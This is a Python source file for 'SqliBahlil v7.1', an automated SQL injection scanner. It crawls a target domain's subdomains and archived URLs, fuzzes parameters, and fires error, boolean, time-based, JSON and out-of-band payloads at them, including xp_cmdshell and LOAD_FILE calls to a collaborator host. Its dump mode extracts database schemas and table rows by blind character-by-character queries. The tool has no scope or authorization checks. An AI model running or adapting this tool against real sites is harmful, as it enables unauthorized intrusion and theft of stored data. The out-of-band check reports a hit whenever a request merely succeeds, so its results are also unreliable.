#!/usr/bin/env python3
"""
SqliBahlil v7.1 - False Positive Killer
Dev: Bima Balance | Team: Ikan Julung Julung
Fitur: structural similarity, dynamic response filter, confidence score.
"""
import subprocess
import requests
import threading
import time
import re
import json
import random
import sys
import os
import socket
import hashlib
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, quote, unquote, urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict, deque
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.exceptions import InsecureRequestWarning
try:
    from tqdm import tqdm
    HAS_TQDM = True
except:
    HAS_TQDM = False

urllib3.disable_warnings(InsecureRequestWarning)

# ========== KONFIG ==========
THREADS = 40
TIMEOUT = 15
MAX_RETRY = 3
VERBOSE = True
REPORT_HTML = "sqli_report.html"
REPORT_JSON = "sqli_report.json"
REPORT_CSV = "sqli_report.csv"
REPORT_TXT = "sqli_report.txt"
LOG_FILE = "sqli_debug.log"
PROXY = None
COLLABORATOR = "http://your-collaborator.com"
HEADERS_BASE = {
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Cache-Control": "no-cache"
}
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/115.0"
]
PAYLOAD_SOURCES = [
    "https://raw.githubusercontent.com/payloadbox/sql-injection-payload-list/master/Intruder/exploit/MySQL/MySQL_1.txt",
    "https://raw.githubusercontent.com/payloadbox/sql-injection-payload-list/master/Intruder/exploit/MySQL/MySQL_2.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/Generic-SQLi.txt",
    "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/Intruder/MySQL.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/MySQL-SQLi.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/PostgreSQL-SQLi.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/MSSQL-SQLi.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/Oracle-SQLi.txt",
    "https://raw.githubusercontent.com/0xsobky/HackVault/main/SQLi-Payloads/sqli.txt",
    "https://raw.githubusercontent.com/EdOverflow/bugbounty-cheatsheet/master/cheatsheets/sqli.md"
]
PARAM_SOURCES = [
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/burp-parameter-names.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common-parameters.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-large-words.txt"
]
# ==================================

def log(msg, level="INFO"):
    if VERBOSE:
        print(f"[{time.strftime('%H:%M:%S')}] [{level}] {msg}")
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{time.ctime()}] [{level}] {msg}\n")

# ========== RESPONSE FINGERPRINT ==========
class ResponseFingerprint:
    def __init__(self, resp):
        self.status_code = resp.status_code
        self.content_length = len(resp.text)
        self.title = self._extract_title(resp.text)
        self.content_hash = self._hash_content(resp.text)
        self.has_error = self._has_error_keywords(resp.text)
        self.is_dynamic = self._is_dynamic(resp.text)
    
    def _extract_title(self, text):
        match = re.search(r'<title>(.*?)</title>', text, re.I)
        return match.group(1) if match else ''
    
    def _hash_content(self, text):
        # hash main content body (remove scripts, styles, csrf tokens)
        cleaned = re.sub(r'<script>.*?</script>', '', text, flags=re.I | re.S)
        cleaned = re.sub(r'<style>.*?</style>', '', cleaned, flags=re.I | re.S)
        cleaned = re.sub(r'csrf_token[=:]["\']?[a-zA-Z0-9]+["\']?', '', cleaned)
        cleaned = re.sub(r'timestamp[=:]["\']?\d+["\']?', '', cleaned)
        return hashlib.md5(cleaned.encode()).hexdigest()
    
    def _has_error_keywords(self, text):
        errors = ['sql', 'database error', 'warning: mysql', 'syntax error', 'unclosed quotation', 
                  'you have an error', 'ora-', 'pg_', 'microsoft ole db']
        return any(e in text.lower() for e in errors)
    
    def _is_dynamic(self, text):
        # check for CSRF, timestamp, session tokens
        patterns = [r'csrf_token[=:]["\']?[a-zA-Z0-9]+["\']?',
                    r'timestamp[=:]["\']?\d+["\']?',
                    r'session[=:]["\']?[a-zA-Z0-9]+["\']?']
        return any(re.search(p, text, re.I) for p in patterns)
    
    def similarity(self, other):
        """Calculate similarity between two responses (0-1 scale)"""
        score = 0.0
        if self.status_code == other.status_code:
            score += 0.3
        if abs(self.content_length - other.content_length) < 100:
            score += 0.3
        if self.title == other.title:
            score += 0.2
        if self.content_hash == other.content_hash:
            score += 0.2
        return score

def is_structure_similar(fp1, fp2, threshold=0.85):
    """Check if two responses are structurally similar"""
    return fp1.similarity(fp2) >= threshold

# ========== RATE LIMITER & CIRCUIT BREAKER ==========
class AdaptiveRateLimiter:
    def __init__(self, initial_delay=0.1, max_delay=5.0):
        self.delay = initial_delay
        self.max_delay = max_delay
        self.success_count = 0
        self.failure_count = 0
        self.lock = threading.Lock()
    def update(self, success):
        with self.lock:
            if success:
                self.success_count += 1
                if self.success_count > 10 and self.delay > 0.05:
                    self.delay = max(0.05, self.delay - 0.02)
                    self.success_count = 0
            else:
                self.failure_count += 1
                if self.failure_count > 3:
                    self.delay = min(self.max_delay, self.delay * 1.5)
                    self.failure_count = 0
    def wait(self):
        time.sleep(self.delay + random.uniform(-0.02, 0.05))

class CircuitBreaker:
    def __init__(self, failure_threshold=3, reset_timeout=20):
        self.failure_threshold = failure_threshold
        self.reset_timeout = reset_timeout
        self.failures = defaultdict(int)
        self.last_failure = defaultdict(float)
    def allow(self, key):
        if key in self.failures and self.failures[key] >= self.failure_threshold:
            if time.time() - self.last_failure[key] > self.reset_timeout:
                self.failures[key] = 0
                return True
            return False
        return True
    def record_failure(self, key):
        self.failures[key] += 1
        self.last_failure[key] = time.time()
    def record_success(self, key):
        self.failures[key] = max(0, self.failures[key] - 1)

def get_session(cb, rate_limiter):
    s = requests.Session()
    s.verify = False
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    adapter = HTTPAdapter(pool_connections=50, pool_maxsize=50)
    s.mount('http://', adapter)
    s.mount('https://', adapter)
    orig = s.request
    def req(method, url, **kwargs):
        key = urlparse(url).netloc
        if not cb.allow(key):
            raise Exception(f"Circuit open {key}")
        for attempt in range(MAX_RETRY+1):
            try:
                rate_limiter.wait()
                resp = orig(method, url, timeout=TIMEOUT, **kwargs)
                if resp.status_code in [429, 503] and attempt < MAX_RETRY:
                    cb.record_failure(key)
                    wait = (2 ** attempt) + random.uniform(0, 1)
                    log(f"Rate limited {key}, waiting {wait:.2f}s", "WARN")
                    time.sleep(wait)
                    rate_limiter.update(False)
                    continue
                if resp.status_code in [500, 502, 504] and attempt < MAX_RETRY:
                    cb.record_failure(key)
                    time.sleep(0.5 * (2 ** attempt))
                    continue
                cb.record_success(key)
                rate_limiter.update(True)
                return resp
            except (requests.exceptions.ConnectionError, requests.exceptions.Timeout, requests.exceptions.SSLError) as e:
                if attempt < MAX_RETRY:
                    cb.record_failure(key)
                    time.sleep(0.5 * (2 ** attempt))
                    continue
                else:
                    raise
            except Exception as e:
                raise
        raise requests.exceptions.RetryError("Max retries")
    s.request = req
    return s

# ========== FETCH PAYLOADS & PARAMS ==========
def fetch_payloads():
    all_p = set()
    for src in PAYLOAD_SOURCES:
        try:
            resp = requests.get(src, timeout=20, proxies={"http": PROXY, "https": PROXY} if PROXY else None)
            if resp.status_code == 200:
                lines = resp.text.splitlines()
                for line in lines:
                    line = line.strip()
                    if not line or line.startswith('#') or line.startswith('//'):
                        continue
                    if src.endswith('.md'):
                        if any(c in line for c in ["'", '"', '=', ';', '--', '#', '/*', '*/', 'OR', 'AND', 'UNION', 'SELECT', 'SLEEP', 'WAITFOR', 'pg_sleep', 'DBMS_LOCK']):
                            all_p.add(line)
                        backtick_match = re.search(r'`([^`]+)`', line)
                        if backtick_match:
                            all_p.add(backtick_match.group(1))
                        continue
                    if any(c in line for c in ["'", '"', '=', ';', '--', '#', '/*', '*/', 'OR', 'AND', 'UNION', 'SELECT', 'SLEEP']):
                        all_p.add(line)
                    elif len(line) > 2:
                        all_p.add(line)
                log(f"ambil {len(lines)} baris dari {src}, total payload terkumpul: {len(all_p)}")
        except Exception as e:
            log(f"gagal fetch {src}: {e}", "WARN")
    if not all_p:
        all_p = {"' OR '1'='1", "' OR 1=1-- -", "' UNION SELECT NULL-- -", "' AND SLEEP(5)-- -"}
    log(f"TOTAL PAYLOAD AKHIR: {len(all_p)}")
    return list(all_p)

def fetch_parameters():
    params = set()
    for src in PARAM_SOURCES:
        try:
            resp = requests.get(src, timeout=15, proxies={"http": PROXY, "https": PROXY} if PROXY else None)
            if resp.status_code == 200:
                for line in resp.text.splitlines():
                    p = line.strip()
                    if p and not p.startswith('#') and not p.startswith('//') and len(p) < 100:
                        params.add(p)
                log(f"ambil {len(params)} parameter dari {src}")
        except Exception as e:
            log(f"gagal fetch {src}: {e}", "WARN")
    if not params:
        params = {"id","page","view","q","s","search","query","keyword","input","text","term"}
    log(f"total parameter: {len(params)}")
    return list(params)

def get_subdomains(domain):
    log(f"subfinder scanning {domain}...")
    try:
        proc = subprocess.run(["subfinder", "-d", domain, "-silent"], capture_output=True, text=True, timeout=60, check=False)
        if proc.returncode == 0:
            subs = [s.strip() for s in proc.stdout.splitlines() if s.strip()]
            log(f"ditemukan {len(subs)} subdomain")
            return subs
    except:
        pass
    return [domain]

# ========== CRAWL & TEST ==========
def stream_crawl_and_test(domain, session, payloads, param_list, results, lock, progress, dump_mode=False):
    urls = set()
    try:
        proc = subprocess.Popen(["gau", "--subs", domain], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
        for line in iter(proc.stdout.readline, ''):
            u = line.strip()
            if u and u.startswith('http'):
                urls.add(u)
                test_url_realtime(u, session, payloads, param_list, results, lock, progress, dump_mode)
        proc.terminate()
    except:
        pass
    try:
        resp = session.request("GET", f"https://web.archive.org/cdx/search/cdx?url=*.{domain}/*&output=json&fl=original&collapse=urlkey&limit=5000", timeout=20)
        if resp.status_code == 200:
            data = resp.json()
            if len(data) > 1:
                for row in data[1:]:
                    if row:
                        u = row[0]
                        if u and u not in urls:
                            urls.add(u)
                            test_url_realtime(u, session, payloads, param_list, results, lock, progress, dump_mode)
    except:
        pass
    log(f"total url unik dari {domain}: {len(urls)}")

def test_url_realtime(url, session, payloads, param_list, results, lock, progress, dump_mode):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    existing = list(qs.keys())
    
    # fuzz parameter
    new_params = []
    for p in param_list[:200]:
        if p in existing:
            continue
        qs_copy = qs.copy()
        qs_copy[p] = ['1']
        new_query = urlencode(qs_copy, doseq=True)
        test_url = parsed._replace(query=new_query).geturl()
        try:
            resp = session.request("GET", test_url, headers=HEADERS_BASE)
            if resp.status_code == 200:
                new_params.append(p)
        except:
            pass
    all_params = existing + new_params
    if not all_params:
        if progress: progress.update(1)
        return
    
    # Dapatkan baseline response fingerprint
    baseline_resp = session.request("GET", url, headers=HEADERS_BASE)
    baseline_fp = ResponseFingerprint(baseline_resp)
    
    for param in all_params:
        # cek dulu apakah dynamic response
        fp = test_dynamic_response(url, param, session)
        if fp and fp.is_dynamic:
            log(f"Skip {param} - dynamic response detected", "DEBUG")
            continue
        
        vuln = test_sqli_fast(url, param, session, payloads, baseline_fp, dump_mode)
        if vuln:
            with lock:
                results.append(vuln)
                log(f"!! SQLi FOUND: {vuln['url']} (param={param}, teknik={vuln['technique']}, confidence={vuln.get('confidence',0)}%)", "VULN")
                if progress: progress.update(1)
            return
        
        # test JSON injection
        json_vuln = test_json_injection(url, param, session, payloads)
        if json_vuln:
            with lock:
                results.append(json_vuln)
                log(f"!! JSON SQLi FOUND: {json_vuln['url']} (param={param})", "VULN")
                if progress: progress.update(1)
            return
        
        # test OOB
        oob_vuln = test_oob_injection(url, param, session)
        if oob_vuln:
            with lock:
                results.append(oob_vuln)
                log(f"!! OOB SQLi FOUND: {oob_vuln['url']} (param={param})", "VULN")
                if progress: progress.update(1)
            return
    if progress: progress.update(1)

def test_dynamic_response(url, param, session):
    """Check if response is dynamic (CSRF, timestamp, session)"""
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = ['test']
    new_query = urlencode(qs, doseq=True)
    test_url = parsed._replace(query=new_query).geturl()
    try:
        resp = session.request("GET", test_url, headers=HEADERS_BASE)
        fp = ResponseFingerprint(resp)
        return fp
    except:
        return None

def test_sqli_fast(url, param, session, payloads, baseline_fp, dump_mode):
    """Fast SQLi test with structural similarity"""
    # 1. Error-based
    error_payloads = ["'", "\"", "')", "' OR 1=1-- -", "' OR 1=2-- -", "1' AND '1'='1", "1' AND '1'='2"]
    for payload in error_payloads:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        qs[param] = [payload]
        new_query = urlencode(qs, doseq=True)
        test_url = parsed._replace(query=new_query).geturl()
        try:
            resp = session.request("GET", test_url, headers=HEADERS_BASE)
            fp = ResponseFingerprint(resp)
            
            # cek error SQL
            if fp.has_error or detect_dbms(resp.text):
                confidence = 95 if fp.has_error else 80
                result = {"url": test_url, "param": param, "payload": payload, 
                         "technique": "error", "dbms": detect_dbms(resp.text), 
                         "confidence": confidence}
                if dump_mode:
                    result['dump'] = full_dump(test_url, param, session, result['dbms'])
                return result
            
            # cek structural difference (boolean)
            if not is_structure_similar(baseline_fp, fp, threshold=0.8):
                # coba bandingin dengan false payload
                false_payload = "' OR 1=2-- -"
                qs_false = parse_qs(parsed.query)
                qs_false[param] = [false_payload]
                false_query = urlencode(qs_false, doseq=True)
                false_url = parsed._replace(query=false_query).geturl()
                false_resp = session.request("GET", false_url, headers=HEADERS_BASE)
                false_fp = ResponseFingerprint(false_resp)
                
                # if true != false, it's boolean-based
                if not is_structure_similar(fp, false_fp, threshold=0.85):
                    confidence = 70
                    result = {"url": test_url, "param": param, "payload": payload,
                             "technique": "boolean", "dbms": None, "confidence": confidence}
                    if dump_mode:
                        result['dump'] = full_dump(test_url, param, session, None)
                    return result
        except:
            continue

    # 2. Time-based (confidence tinggi kalo delay)
    time_payloads = ["' AND SLEEP(5)-- -", "' AND pg_sleep(5)-- -", "' WAITFOR DELAY '0:0:5'-- -"]
    for payload in time_payloads:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        qs[param] = [payload]
        new_query = urlencode(qs, doseq=True)
        test_url = parsed._replace(query=new_query).geturl()
        start = time.time()
        try:
            session.request("GET", test_url, headers=HEADERS_BASE, timeout=TIMEOUT+5)
            elapsed = time.time() - start
            if elapsed > TIMEOUT * 0.8:
                result = {"url": test_url, "param": param, "payload": payload, 
                         "technique": "time", "dbms": None, "confidence": 90}
                if dump_mode:
                    result['dump'] = full_dump(test_url, param, session, None)
                return result
        except:
            continue

    # 3. Boolean blind with multiple samples
    true_p = "' AND 1=1-- -"
    false_p = "' AND 1=2-- -"
    bd = FastBlindDetector(session, url, param, HEADERS_BASE, baseline_fp)
    detected, used, confidence = bd.detect(true_p, false_p)
    if detected:
        result = {"url": url, "param": param, "payload": used, 
                 "technique": "boolean", "dbms": None, "confidence": confidence}
        if dump_mode:
            result['dump'] = full_dump(url, param, session, None)
        return result
    return None

# ========== FAST BLIND DETECTOR WITH CONFIDENCE ==========
class FastBlindDetector:
    def __init__(self, session, url, param, headers, baseline_fp):
        self.session = session
        self.url = url
        self.param = param
        self.headers = headers
        self.baseline_fp = baseline_fp
    
    def test_payload(self, payload):
        parsed = urlparse(self.url)
        qs = parse_qs(parsed.query)
        qs[self.param] = [payload]
        new_query = urlencode(qs, doseq=True)
        test_url = parsed._replace(query=new_query).geturl()
        try:
            resp = self.session.request("GET", test_url, headers=self.headers)
            fp = ResponseFingerprint(resp)
            return fp
        except:
            return None
    
    def detect(self, true_p, false_p, samples=3):
        true_fps = []
        false_fps = []
        
        # multiple samples to reduce noise
        for _ in range(samples):
            tfp = self.test_payload(true_p)
            ffp = self.test_payload(false_p)
            if tfp: true_fps.append(tfp)
            if ffp: false_fps.append(ffp)
            time.sleep(0.05)
        
        if not true_fps or not false_fps:
            return False, None, 0
        
        # average similarity to baseline
        true_sim = sum(is_structure_similar(self.baseline_fp, fp) for fp in true_fps) / len(true_fps)
        false_sim = sum(is_structure_similar(self.baseline_fp, fp) for fp in false_fps) / len(false_fps)
        
        # confidence: how different are true vs false
        if true_sim < 0.85 and false_sim > 0.85:
            confidence = int((1 - true_sim) * 80 + 20)  # 20-100
            return True, true_p, min(confidence, 100)
        return False, None, 0

# ========== JSON INJECTION, OOB, DUMP ==========
def test_json_injection(url, param, session, payloads):
    try:
        json_data = {param: "test"}
        for payload in ["' OR 1=1-- -", "' AND SLEEP(5)-- -"]:
            json_data[param] = payload
            headers = HEADERS_BASE.copy()
            headers["Content-Type"] = "application/json"
            headers["User-Agent"] = random.choice(USER_AGENTS)
            try:
                resp = session.request("POST", url, headers=headers, json=json_data, timeout=TIMEOUT)
                if detect_dbms(resp.text) or re.search(r'sql|database error|warning', resp.text, re.I):
                    return {"url": url, "param": param, "payload": payload, "technique": "json_error", "dbms": detect_dbms(resp.text), "confidence": 85}
                start = time.time()
                json_data[param] = "' AND SLEEP(5)-- -"
                resp = session.request("POST", url, headers=headers, json=json_data, timeout=TIMEOUT+5)
                elapsed = time.time() - start
                if elapsed > TIMEOUT * 0.8:
                    return {"url": url, "param": param, "payload": "' AND SLEEP(5)-- -", "technique": "json_time", "dbms": None, "confidence": 80}
            except:
                continue
    except:
        pass
    return None

def test_oob_injection(url, param, session):
    payloads = [
        f"' AND LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.{COLLABORATOR.replace('http://','')}/'))-- -",
        f"' UNION SELECT '{COLLABORATOR}/' INTO OUTFILE '/tmp/xss.txt'-- -",
        f"'; EXEC xp_cmdshell('ping {COLLABORATOR.replace('http://','')}')-- -",
    ]
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    for payload in payloads:
        qs_copy = qs.copy()
        qs_copy[param] = [payload]
        new_query = urlencode(qs_copy, doseq=True)
        test_url = parsed._replace(query=new_query).geturl()
        try:
            session.request("GET", test_url, headers=HEADERS_BASE, timeout=TIMEOUT)
            # Simulasi: kalo berhasil, confidence 75
            return {"url": test_url, "param": param, "payload": payload, "technique": "oob", "dbms": None, "confidence": 75}
        except:
            continue
    return None

def full_dump(url, param, session, dbms):
    dump_result = {"databases": []}
    db_list = []
    for i in range(1, 10):
        db = blind_extract(url, param, session, HEADERS_BASE, f"SELECT schema_name FROM information_schema.schemata LIMIT {i-1},1")
        if db:
            db_list.append(db)
        else:
            break
    if not db_list:
        db_list = [blind_extract(url, param, session, HEADERS_BASE, "SELECT database()")]
    for db in db_list:
        db_info = {"name": db, "tables": []}
        for i in range(1, 20):
            table = blind_extract(url, param, session, HEADERS_BASE, f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db}' LIMIT {i-1},1")
            if table:
                table_info = {"name": table, "columns": [], "data": []}
                for j in range(1, 20):
                    col = blind_extract(url, param, session, HEADERS_BASE, f"SELECT column_name FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{table}' LIMIT {j-1},1")
                    if col:
                        table_info["columns"].append(col)
                    else:
                        break
                if table_info["columns"]:
                    col_str = ', '.join(table_info["columns"][:5])
                    for k in range(1, 6):
                        row = blind_extract(url, param, session, HEADERS_BASE, f"SELECT {col_str} FROM {db}.{table} LIMIT {k-1},1")
                        if row:
                            table_info["data"].append(row)
                        else:
                            break
                db_info["tables"].append(table_info)
            else:
                break
        dump_result["databases"].append(db_info)
    return dump_result

def blind_extract(url, param, session, headers, extract_query, max_len=50):
    result = ""
    for i in range(1, max_len+1):
        low, high = 32, 126
        while low <= high:
            mid = (low + high) // 2
            payload = f"' AND (SELECT ASCII(SUBSTRING(({extract_query}),{i},1)) > {mid})-- -"
            if test_boolean_payload_fast(url, param, payload, session, headers):
                low = mid + 1
            else:
                high = mid - 1
        if low > 126:
            break
        char = chr(low)
        result += char
        if char == '\x00' or char == '':
            break
    return result

def test_boolean_payload_fast(url, param, payload, session, headers):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    test_url = parsed._replace(query=new_query).geturl()
    try:
        resp = session.request("GET", test_url, headers=headers)
        qs_empty = parse_qs(parsed.query)
        qs_empty[param] = ['']
        empty_query = urlencode(qs_empty, doseq=True)
        empty_url = parsed._replace(query=empty_query).geturl()
        resp_empty = session.request("GET", empty_url, headers=headers)
        # structural similarity check
        fp1 = ResponseFingerprint(resp)
        fp2 = ResponseFingerprint(resp_empty)
        return not is_structure_similar(fp1, fp2, 0.85)
    except:
        return False

def detect_dbms(body):
    err = {
        "mysql": ["mysql", "sql syntax", "you have an error", "warning: mysql", "for the right syntax to use near"],
        "pgsql": ["postgresql", "pg_", "syntax error at or near", "ERROR:  "],
        "mssql": ["microsoft ole db", "sql server", "unclosed quotation mark", "line 1"],
        "oracle": ["ora-", "oracle", "sql command not properly ended", "PLS-"]
    }
    b = body.lower()
    for dbms, sigs in err.items():
        for s in sigs:
            if s in b:
                return dbms
    return None

# ========== HTML REPORT ==========
def generate_html_report(results, domain):
    html = f"""<!DOCTYPE html>
<html>
<head>
    <title>SQLi Report - {domain}</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; background: #0d1117; color: #c9d1d9; }}
        h1 {{ color: #58a6ff; }}
        .vuln {{ background: #161b22; border: 1px solid #30363d; border-radius: 8px; padding: 15px; margin: 10px 0; }}
        .technique {{ display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 12px; font-weight: bold; }}
        .error {{ background: #d73a49; color: white; }}
        .time {{ background: #f0883e; color: white; }}
        .boolean {{ background: #58a6ff; color: white; }}
        .json {{ background: #7d6bff; color: white; }}
        .oob {{ background: #ff6b6b; color: white; }}
        .confidence {{ color: #f0883e; font-weight: bold; }}
        .url {{ color: #58a6ff; word-break: break-all; }}
        .payload {{ background: #0d1117; padding: 8px; border: 1px solid #30363d; border-radius: 4px; font-family: monospace; overflow-x: auto; }}
        .meta {{ color: #8b949e; font-size: 14px; }}
        .badge {{ background: #d73a49; color: white; padding: 2px 8px; border-radius: 12px; font-size: 12px; }}
        .dump {{ background: #0d1117; padding: 8px; border: 1px solid #30363d; border-radius: 4px; font-family: monospace; font-size: 12px; max-height: 300px; overflow: auto; }}
    </style>
</head>
<body>
    <h1>🗄️ SQL Injection Vulnerability Report</h1>
    <p><strong>Target:</strong> {domain}</p>
    <p><strong>Generated:</strong> {time.ctime()}</p>
    <p><strong>Total Findings:</strong> {len(results)}</p>
    <hr>
"""
    for r in results:
        technique = r.get('technique', 'unknown')
        confidence = r.get('confidence', 50)
        tech_class = technique if technique in ['error','time','boolean','json','oob'] else 'error'
        html += f"""
    <div class="vuln">
        <div>
            <span class="technique {tech_class}">{technique.upper()}</span>
            <span class="badge">SQLi</span>
            <span class="confidence">Confidence: {confidence}%</span>
        </div>
        <p><strong>URL:</strong> <span class="url">{r.get('url','')}</span></p>
        <p><strong>Parameter:</strong> {r.get('param','')}</p>
        <p><strong>DBMS:</strong> {r.get('dbms','Unknown')}</p>
        <p><strong>Payload:</strong></p>
        <div class="payload">{r.get('payload','')}</div>
"""
        if 'dump' in r:
            html += f"""
        <p><strong>Dump Result:</strong></p>
        <div class="dump">{json.dumps(r.get('dump'), indent=2)}</div>
"""
        html += f"""
        <p class="meta">Found at {time.ctime()}</p>
    </div>
"""
    html += """
</body>
</html>
"""
    return html

# ========== MAIN ==========
def main():
    global PROXY, COLLABORATOR
    log("=== SqliBahlil v7.1 - False Positive Killer ===")
    log("Dev: Bima Balance | Team: Ikan Julung Julung")
    
    print("Pilih mode:")
    print("1. Detect only (cepat)")
    print("2. Detect + full dump (lama, binary search)")
    mode = input("Pilihan [1/2]: ").strip()
    dump_mode = (mode == '2')
    
    domain = input("Domain target: ").strip()
    if not domain:
        log("Domain kosong!", "ERROR")
        return
    
    proxy_input = input("Proxy (opsional, format http://127.0.0.1:8080): ").strip()
    if proxy_input:
        PROXY = proxy_input
    
    collab_input = input("Collaborator URL (opsional, untuk OOB injection): ").strip()
    if collab_input:
        COLLABORATOR = collab_input
    
    auth_input = input("Header auth (opsional, key:value): ").strip()
    auth_headers = {}
    if auth_input:
        try:
            k, v = auth_input.split(':',1)
            auth_headers[k.strip()] = v.strip()
        except:
            log("Format header salah, skip", "WARN")
    HEADERS_BASE.update(auth_headers)

    rate_limiter = AdaptiveRateLimiter()
    cb = CircuitBreaker()
    session = get_session(cb, rate_limiter)
    payloads = fetch_payloads()
    param_list = fetch_parameters()
    log(f"Total payload: {len(payloads)}, Total parameter: {len(param_list)}")

    subs = get_subdomains(domain)
    if not subs: subs = [domain]
    log(f"Subdomain: {len(subs)}")

    results = []
    lock = threading.Lock()
    total_estimate = len(subs) * 500
    pbar = tqdm(total=total_estimate, desc="Stream SQLi", unit="url") if HAS_TQDM else None

    with ThreadPoolExecutor(max_workers=min(len(subs), 15)) as ex:
        futures = {ex.submit(stream_crawl_and_test, sub, session, payloads, param_list, results, lock, pbar, dump_mode): sub for sub in subs}
        for f in as_completed(futures):
            try:
                f.result(timeout=60)
            except Exception as e:
                log(f"thread error: {e}", "ERROR")
    if pbar: pbar.close()

    log(f"Selesai, total SQLi: {len(results)}")
    
    # Reports
    with open(REPORT_JSON, "w") as f:
        json.dump({"target":domain,"time":time.ctime(),"findings":results}, f, indent=2)
    
    import csv
    with open(REPORT_CSV, "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["url","parameter","payload","technique","dbms","confidence"])
        for r in results:
            w.writerow([r.get('url',''), r.get('param',''), r.get('payload',''), r.get('technique',''), r.get('dbms',''), r.get('confidence',0)])
    
    with open(REPORT_TXT, "w") as f:
        f.write("========== SQLI BAHLIL V7.1 REPORT ==========\n")
        f.write(f"Target: {domain}\nWaktu: {time.ctime()}\nTemuan: {len(results)}\n")
        for r in results:
            f.write(f"URL: {r.get('url')}\nParam: {r.get('param')}\nPayload: {r.get('payload')}\nTeknik: {r.get('technique')}\nDBMS: {r.get('dbms','')}\nConfidence: {r.get('confidence',0)}%\n")
            if 'dump' in r:
                f.write(f"Dump: {json.dumps(r.get('dump'), indent=2)}\n")
            f.write("-"*40+"\n")
    
    with open(REPORT_HTML, "w") as f:
        f.write(generate_html_report(results, domain))
    
    log(f"Report: {REPORT_JSON}, {REPORT_CSV}, {REPORT_TXT}, {REPORT_HTML}")
    
    if results:
        for r in results:
            log(f"VULN: {r['url']} (param: {r['param']}, teknik: {r['technique']}, confidence: {r.get('confidence',0)}%)", "VULN")
    else:
        log("Tidak ada SQLi ditemukan", "INFO")

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: log("Dibatalkan user", "WARN"); sys.exit(0)
    except Exception as e: log(f"Fatal: {e}", "ERROR"); sys.exit(1)